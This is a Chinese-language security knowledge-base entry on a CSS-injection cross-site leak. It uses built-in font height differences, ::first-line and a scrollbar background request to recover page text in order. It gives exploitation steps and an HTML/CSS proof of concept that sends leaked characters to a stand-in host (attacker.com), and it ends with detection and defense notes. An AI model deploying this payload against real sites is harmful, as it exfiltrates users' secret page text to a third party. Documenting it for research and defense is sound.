---
id: web-generic-xs-leaks-css-font-height-first-line-scrollbar-exfil
title: 内建字体高度差 + ::first-line + 滚动条外带：按可见字符逐位恢复文本顺序
type: scenario
domain: web
path: web/generic/xs-leaks
technique: css-font-height-first-line-scrollbar-exfil
tags:
- web
- css-injection
- xs-leaks
- exfiltration
- font
- scrollbar
- first-line
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1099
  verified_at: '2026-12-13T01:06:23+08:00'
  notes: 已对照原文9.2节与图06核对：Comic Sans 与 Courier New 高度差、height40/width20/font-size0/first-line、滚动条背景回连与逐位加宽流程均一致；未实测
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-css-font-height-first-line-scrollbar-exfil/
draft: false
kb_aliases:
- 字体高度差分 oracle
- first-line 单字泄露
- 滚动条背景外带
- 文本顺序泄露
- Comic Sans 高度侧信道
---

## 一句话结论

不加载外部字体也能做文本外带：利用内建字体高度差异（如 Comic Sans MS 高于 Courier New）建立高度 oracle——候选字符命中时改用高字体，把容器高度设在两种字高之间并开启纵向滚动，`::-webkit-scrollbar:vertical` 的背景 URL 只在滚动条出现时被请求；再用 `font-size:0` + `::first-line{font-size:30px}` 配合逐级加宽的容器把“可见字符”限定为第 N 个字符，即可按位恢复文本顺序（重复字符仍需另想办法）。

## 原理

- 不同字体的行高/字形高度不同；若把 `@font-face { font-family:"fa"; src:local('Comic Sans MS'); unicode-range:U+41 }` 放在字体列表首位，只有字符 `A` 会用高字体渲染，元素内容高度变大。
- 容器 `height` 取两种字高之间、`overflow-y:auto` 时，内容超高才出现纵向滚动条；`div::-webkit-scrollbar:vertical { background:url(attacker) }` 让滚动条出现即产生请求，形成“该字符是否在渲染文本中”的布尔 oracle。
- **限定到单个字符**：`font-size:0` 让所有字宽高为 0，`::first-line{font-size:30px}` 只恢复第一行的字号；容器宽度只够一个字符（如 20px）时第一行只有第一个字符可见（`word-break:break-all` 强制逐字换行）。其余字符字号为 0，不会触发高度/宽度变化。
- **逐位推进**：把容器宽度加宽到容纳前两个字符（40px）、前三个（60px）……每轮用 CSS animation 轮换 `font-family`（fa/fb/fc…）与对应回连变量，命中即说明第 N 位是该字符；服务器按收到请求的顺序即可还原文本。
- **为什么有效**：CSS 无法读取文本，但“文本中是否渲染了某字符”会改变布局；滚动条是布局结果的可观测副作用，其背景图请求就是跨域布尔通道。无需外部字体（`src:local`），规避 `font-src` 对远程字体的限制。

## 触发条件

- 存在 CSS 注入，且目标文本位于可被样式化的元素中。
- 受害者使用 Chromium/WebKit（支持 `::-webkit-scrollbar` 伪元素；Firefox 不支持）。
- CSP `img-src`/`default-src` 允许攻击者域名的图片请求（滚动条背景）。
- 目标环境存在高度明显不同的内建字体对（如 Comic Sans MS / Courier New；Windows 常见）。
- 需要已知/可枚举字符集；重复字符不会重复发请求，单纯高度 oracle 无法统计重复次数。

## 利用步骤

1. 选定一对高度不同的内建字体，确定两种字高（如默认 30px、Comic Sans 45px），容器高度取中间值（40px）。
2. 为候选字符各建一个 `@font-face`：`src:local('高字体')` + `unicode-range` 限定该字符；字体列表为 `fa, "低字体"`。
3. 注入滚动条背景规则：`div::-webkit-scrollbar{background:blue}`、`div::-webkit-scrollbar:vertical{background:url(https://attacker/?q=<char>)}`。
4. 设置 `font-size:0; width:20px; height:40px; overflow-y:auto; overflow-x:hidden; word-break:break-all;` 与 `div::first-line{font-size:30px}`，使第一行只显示第一个字符。
5. 轮换 `font-family` 为每个候选字符的字体；哪个候选触发滚动条请求，第一位就是哪个字符。
6. 把宽度逐级增大（40px、60px…）并按同样方式轮换字体，依次确定第 2、3…位；用 CSS animation 自动轮换字体与回连变量。
7. 拼接得到文本顺序；重复字符需结合其它 oracle（如连字宽度/滚动条连字）另行确认。

## PoC

```html
<style>
  @font-face {
    font-family: "fa";
    src: local('Comic Sans MS');
    font-style: monospace;
    unicode-range: U+41; /* A */
  }
  div {
    font-size: 0px;
    height: 40px;      /* 介于 30px 与 45px 之间 */
    width: 20px;       /* 第一行只容纳一个字符 */
    font-family: fa, "Courier New";
    letter-spacing: 0px;
    word-break: break-all;
    overflow-y: auto;
    overflow-x: hidden;
    --leak: url(http://attacker.com/?q=A);
  }
  div::first-line { font-size: 30px; }
  div::-webkit-scrollbar { background: blue; }
  div::-webkit-scrollbar:vertical { background: var(--leak); }
</style>
Secret: <div>CBAD</div>
<!-- 若第一行字符为 A：A 用 Comic Sans 渲染，高度超过 40px，出现纵向滚动条 → 请求 ?q=A -->
```

```text
逐位流程（示例文本 ACB）：
1. 宽度 20px，第一行仅 A；轮换字体：fa 命中（滚动条请求 A）
2. 宽度 40px，第一行 AC；轮换：fa 的请求已发过不再重复，fc 命中（请求 C）
3. 宽度 60px，第一行 ACB；fb 命中（请求 B）
服务器依序收到 A、C、B → 还原顺序
```

## 变体与关联

- 变体：滚动条方向可换成横向（`::-webkit-scrollbar:horizontal`）+ 宽度差（连字/字宽差异），见连字卡。
- 变体：用 `height` 差分 + `overflow` 触发其它可观测副作用（元素是否加载背景、`:target`、position 变化）也可作为 oracle，但滚动条最直接。
- 关联：`[[web-generic-xs-leaks-css-unicode-range-charset-exfil]]`（先用字符集缩小候选）、`[[web-generic-xs-leaks-css-ligature-font-scrollbar-exfil]]`（宽度/连字 oracle，可解决重复字符）、`[[web-generic-xs-leaks-css-attribute-selector-exfil]]`。
- 边界：Firefox 不支持 `::-webkit-scrollbar`；系统缺少高字体时 oracle 不成立；同一背景 URL 只加载一次，重复字符/重复候选不会重复请求，需要按轮更换 URL 或变量；CSP 严格限制图片来源时无回连。

## 检测与防御

- 检测：CSS 中出现 `src:local(` + 单码点 `unicode-range`、`::-webkit-scrollbar` 背景 URL、`::first-line{font-size`、`font-size:0` 与窄容器组合；短时间同一页面携带大量不同样式的加载。
- 防御：CSS 注入防护；`img-src`/`default-src` 白名单；敏感文本不直接渲染为可样式化 DOM；对异常滚动条/字体加载与高频回连做监控。
